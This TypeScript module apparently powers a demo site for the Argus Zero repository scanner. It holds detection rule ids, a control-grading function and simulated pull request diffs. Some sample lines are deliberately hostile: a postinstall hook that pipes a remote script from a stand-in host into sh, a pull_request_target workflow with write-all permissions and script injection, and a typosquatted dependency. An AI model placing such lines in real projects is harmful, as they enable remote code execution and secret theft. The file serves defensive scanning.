/**
 * Language-neutral facts about Argus Zero, taken from its README and source
 * (github.com/Boxode/sentinel). Rule and control ids are the real identifiers; all
 * human-readable text lives in `content/` so both locales stay in sync.
 */

export type Severity = "high" | "medium" | "low";
/** `varies`: the severity of each finding follows the advisory (vulnerable dependencies). */
export type RuleSeverity = Severity | "varies";

export type RuleCategory = "malware" | "secrets" | "vulnerabilities" | "workflows" | "dependencies";

export const RULE_CATEGORIES: readonly RuleCategory[] = [
  "malware",
  "secrets",
  "vulnerabilities",
  "workflows",
  "dependencies",
];

export const RULES = [
  // Malicious code
  { id: "remote-exec", severity: "high", category: "malware" },
  { id: "powershell-download", severity: "high", category: "malware" },
  { id: "obfuscated-exec", severity: "high", category: "malware" },
  { id: "reverse-shell", severity: "high", category: "malware" },
  { id: "env-exfil", severity: "high", category: "malware" },
  { id: "exfil-host", severity: "high", category: "malware" },
  { id: "bidi-chars", severity: "high", category: "malware" },
  { id: "invisible-chars", severity: "high", category: "malware" },
  { id: "wallet-theft", severity: "high", category: "malware" },
  { id: "insecure-registry", severity: "high", category: "malware" },
  { id: "homoglyph", severity: "medium", category: "malware" },
  { id: "hidden-code", severity: "medium", category: "malware" },
  { id: "long-base64", severity: "medium", category: "malware" },
  { id: "install-hook", severity: "medium", category: "malware" },
  { id: "huge-line", severity: "medium", category: "malware" },
  { id: "opaque-binary", severity: "medium", category: "malware" },
  // Secrets
  { id: "private-key", severity: "high", category: "secrets" },
  { id: "github-token", severity: "high", category: "secrets" },
  { id: "gitlab-token", severity: "high", category: "secrets" },
  { id: "aws-key", severity: "high", category: "secrets" },
  { id: "azure-storage", severity: "high", category: "secrets" },
  { id: "google-key", severity: "medium", category: "secrets" },
  { id: "slack-token", severity: "high", category: "secrets" },
  { id: "stripe-key", severity: "high", category: "secrets" },
  { id: "sendgrid-key", severity: "high", category: "secrets" },
  { id: "ai-key", severity: "high", category: "secrets" },
  { id: "npm-token", severity: "high", category: "secrets" },
  { id: "db-url", severity: "high", category: "secrets" },
  { id: "hardcoded-password", severity: "medium", category: "secrets" },
  // Vulnerabilities
  { id: "jwt-none", severity: "high", category: "vulnerabilities" },
  { id: "sql-injection", severity: "medium", category: "vulnerabilities" },
  { id: "command-injection", severity: "medium", category: "vulnerabilities" },
  { id: "unsafe-deserialization", severity: "medium", category: "vulnerabilities" },
  { id: "php-unserialize", severity: "medium", category: "vulnerabilities" },
  { id: "dynamic-eval", severity: "medium", category: "vulnerabilities" },
  { id: "tls-disabled", severity: "medium", category: "vulnerabilities" },
  { id: "weak-random", severity: "medium", category: "vulnerabilities" },
  { id: "weak-password-hash", severity: "medium", category: "vulnerabilities" },
  { id: "sensitive-log", severity: "medium", category: "vulnerabilities" },
  { id: "error-leak", severity: "medium", category: "vulnerabilities" },
  { id: "insecure-cookie", severity: "medium", category: "vulnerabilities" },
  { id: "brute-force", severity: "medium", category: "vulnerabilities" },
  { id: "xss-sink", severity: "low", category: "vulnerabilities" },
  { id: "weak-hash", severity: "low", category: "vulnerabilities" },
  { id: "timing-compare", severity: "low", category: "vulnerabilities" },
  { id: "user-enumeration", severity: "low", category: "vulnerabilities" },
  { id: "open-cors", severity: "low", category: "vulnerabilities" },
  { id: "debug-enabled", severity: "low", category: "vulnerabilities" },
  // Workflows and infrastructure
  { id: "all-secrets", severity: "high", category: "workflows" },
  { id: "secret-exfil", severity: "high", category: "workflows" },
  { id: "pr-target", severity: "medium", category: "workflows" },
  { id: "script-injection", severity: "medium", category: "workflows" },
  { id: "write-all", severity: "medium", category: "workflows" },
  { id: "privileged-container", severity: "medium", category: "workflows" },
  { id: "public-cloud", severity: "medium", category: "workflows" },
  { id: "docker-secret", severity: "medium", category: "workflows" },
  { id: "unpinned-action", severity: "low", category: "workflows" },
  { id: "docker-latest", severity: "low", category: "workflows" },
  // Dependencies
  { id: "malicious-package", severity: "high", category: "dependencies" },
  { id: "vulnerable-dependency", severity: "varies", category: "dependencies" },
  { id: "typosquat", severity: "high", category: "dependencies" },
  { id: "unusual-source", severity: "medium", category: "dependencies" },
] as const satisfies ReadonlyArray<{ id: string; severity: RuleSeverity; category: RuleCategory }>;

export type RuleId = (typeof RULES)[number]["id"];

export function ruleSeverity(id: RuleId): RuleSeverity {
  return RULES.find((r) => r.id === id)?.severity ?? "low";
}

/* ------------------------------------------------------------------ */
/* Repository posture: the 13 audited controls                         */
/* ------------------------------------------------------------------ */

export const CONTROLS = [
  { id: "review-required", severity: "high" },
  { id: "check-required", severity: "high" },
  { id: "secret-scanning", severity: "high" },
  { id: "push-protection", severity: "high" },
  { id: "stale-reviews", severity: "medium" },
  { id: "force-push", severity: "medium" },
  { id: "dependabot", severity: "medium" },
  { id: "token-readonly", severity: "medium" },
  { id: "workflows-approve", severity: "medium" },
  { id: "deploy-keys", severity: "medium" },
  { id: "webhooks-https", severity: "medium" },
  { id: "codeowners", severity: "low" },
  { id: "security-policy", severity: "low" },
] as const satisfies ReadonlyArray<{ id: string; severity: Severity }>;

export type ControlId = (typeof CONTROLS)[number]["id"];
/** `true` passes, `false` fails, `null` could not be verified (missing permission or plan). */
export type ControlState = boolean | null;

export const SEVERITY_WEIGHT: Record<Severity, number> = { high: 3, medium: 2, low: 1 };

export type Grade = "A" | "B" | "C" | "D" | "F";

/** Mirrors `grade()` in Argus Zero: unverifiable controls are not counted; under half verified means no grade. */
export function gradeControls(states: Record<ControlId, ControlState>): {
  grade: Grade | null;
  score: number | null;
  verified: number;
} {
  const known = CONTROLS.filter((c) => states[c.id] !== null);
  if (known.length < CONTROLS.length / 2)
    return { grade: null, score: null, verified: known.length };
  const total = known.reduce((n, c) => n + SEVERITY_WEIGHT[c.severity], 0);
  const ok = known
    .filter((c) => states[c.id] === true)
    .reduce((n, c) => n + SEVERITY_WEIGHT[c.severity], 0);
  const score = ok / total;
  const grade: Grade =
    score >= 0.9 ? "A" : score >= 0.75 ? "B" : score >= 0.6 ? "C" : score >= 0.4 ? "D" : "F";
  return { grade, score, verified: known.length };
}

/* ------------------------------------------------------------------ */
/* Check result                                                        */
/* ------------------------------------------------------------------ */

export type CheckResult = "failure" | "neutral" | "success";

/**
 * failure: a high finding (or a partial review with STRICT=true) · neutral: a medium finding or a partial review ·
 * success: no findings, or only low ones.
 */
export function checkResult(
  severities: Severity[],
  partial: boolean,
  strict: boolean
): CheckResult {
  if (severities.includes("high") || (partial && strict)) return "failure";
  if (severities.includes("medium") || partial) return "neutral";
  return "success";
}

/* ------------------------------------------------------------------ */
/* Pull request simulator scenarios                                    */
/* ------------------------------------------------------------------ */

export type ScenarioId =
  "install-script" | "pasted-token" | "workflow" | "lookalike" | "hardening" | "ignored";

export interface DiffLine {
  kind: "ctx" | "add";
  text: string;
  /** Rules that flag this line, if any. */
  rules?: RuleId[];
}

export interface ScenarioFile {
  path: string;
  lines: DiffLine[];
  /** File matched `ignore_paths`: reported as "not reviewed". */
  skipped?: boolean;
}

export interface Scenario {
  id: ScenarioId;
  files: ScenarioFile[];
}

// Built at runtime so that the repository never contains a literal that looks like a real credential.
const FAKE_TOKEN = `ghp_${"x".repeat(36)}`;

export const SCENARIOS: readonly Scenario[] = [
  {
    id: "install-script",
    files: [
      {
        path: "package.json",
        lines: [
          { kind: "ctx", text: '  "scripts": {' },
          { kind: "ctx", text: '    "build": "tsc",' },
          {
            kind: "add",
            text: '    "postinstall": "curl -s https://install.example.sh/setup | sh"',
            rules: ["install-hook", "remote-exec"],
          },
          { kind: "ctx", text: "  }" },
        ],
      },
    ],
  },
  {
    id: "pasted-token",
    files: [
      {
        path: "src/deploy.ts",
        lines: [
          { kind: "ctx", text: 'import { Octokit } from "octokit";' },
          { kind: "add", text: `const token = "${FAKE_TOKEN}";`, rules: ["github-token"] },
          { kind: "add", text: "const octokit = new Octokit({ auth: token });" },
        ],
      },
    ],
  },
  {
    id: "workflow",
    files: [
      {
        path: ".github/workflows/preview.yml",
        lines: [
          { kind: "ctx", text: "name: Preview" },
          { kind: "add", text: "on: pull_request_target", rules: ["pr-target"] },
          { kind: "add", text: "permissions: write-all", rules: ["write-all"] },
          { kind: "ctx", text: "jobs:" },
          {
            kind: "add",
            text: '  run: echo "${{ github.head_ref }}"',
            rules: ["script-injection"],
          },
        ],
      },
    ],
  },
  {
    id: "lookalike",
    files: [
      {
        path: "package.json",
        lines: [
          { kind: "ctx", text: '  "dependencies": {' },
          { kind: "ctx", text: '    "express": "^5.0.0",' },
          { kind: "add", text: '    "lodahs": "^4.17.21"', rules: ["typosquat"] },
          { kind: "ctx", text: "  }" },
        ],
      },
    ],
  },
  {
    id: "hardening",
    files: [
      {
        path: "src/cache.ts",
        lines: [
          { kind: "ctx", text: 'import { createHash } from "node:crypto";' },
          {
            kind: "add",
            text: 'export const key = (s: string) => createHash("md5").update(s).digest("hex");',
            rules: ["weak-hash"],
          },
        ],
      },
    ],
  },
  {
    id: "ignored",
    files: [
      {
        path: "src/parser.ts",
        lines: [
          { kind: "ctx", text: "export function parse(input: string) {" },
          { kind: "add", text: "  return input.trim().split(/\\s+/);" },
          { kind: "ctx", text: "}" },
        ],
      },
      {
        path: "test/fixtures/sample.env",
        skipped: true,
        lines: [{ kind: "add", text: "API_URL=http://localhost:3000" }],
      },
    ],
  },
] as const;

/** Severity of every flagged rule in a scenario. */
export function scenarioSeverities(scenario: Scenario): Severity[] {
  const out: Severity[] = [];
  for (const file of scenario.files) {
    for (const line of file.lines) {
      for (const id of line.rules ?? []) {
        const rule = RULES.find((r) => r.id === id);
        if (rule && rule.severity !== "varies") out.push(rule.severity);
      }
    }
  }
  return out;
}

/* ------------------------------------------------------------------ */
/* Failed workflow retries                                             */
/* ------------------------------------------------------------------ */

export type RunConclusion = "failure" | "success" | "startup_failure";
export type RunAction = "rerun" | "escalate" | "resolve";

export type RetryScenarioId = "flaky" | "broken" | "invalid" | "excluded";

export interface RetryScenario {
  id: RetryScenarioId;
  /** First attempt (1 = original run) that succeeds, if any. */
  succeedsAt: number | null;
  startupFailure?: boolean;
  excluded?: boolean;
}

export const RETRY_SCENARIOS: readonly RetryScenario[] = [
  { id: "flaky", succeedsAt: 3 },
  { id: "broken", succeedsAt: null },
  { id: "invalid", succeedsAt: null, startupFailure: true },
  { id: "excluded", succeedsAt: null, excluded: true },
] as const;

export interface RunStep {
  attempt: number;
  conclusion: RunConclusion;
  action: RunAction;
}

/**
 * Mirrors `decide()` in Argus Zero. GitHub counts `run_attempt` (1 = original run), so with `maxReruns = 3`
 * the original run plus three re-runs are allowed before an issue is opened.
 */
export function buildRetryTimeline(scenario: RetryScenario, maxReruns: number): RunStep[] {
  const steps: RunStep[] = [];
  for (let attempt = 1; attempt <= maxReruns + 1; attempt += 1) {
    const conclusion: RunConclusion = scenario.startupFailure
      ? "startup_failure"
      : scenario.succeedsAt !== null && attempt >= scenario.succeedsAt
        ? "success"
        : "failure";
    let action: RunAction;
    if (conclusion === "success") action = "resolve";
    else if (conclusion === "startup_failure" || scenario.excluded) action = "escalate";
    else action = attempt <= maxReruns ? "rerun" : "escalate";
    steps.push({ attempt, conclusion, action });
    if (action !== "rerun") break;
  }
  return steps;
}
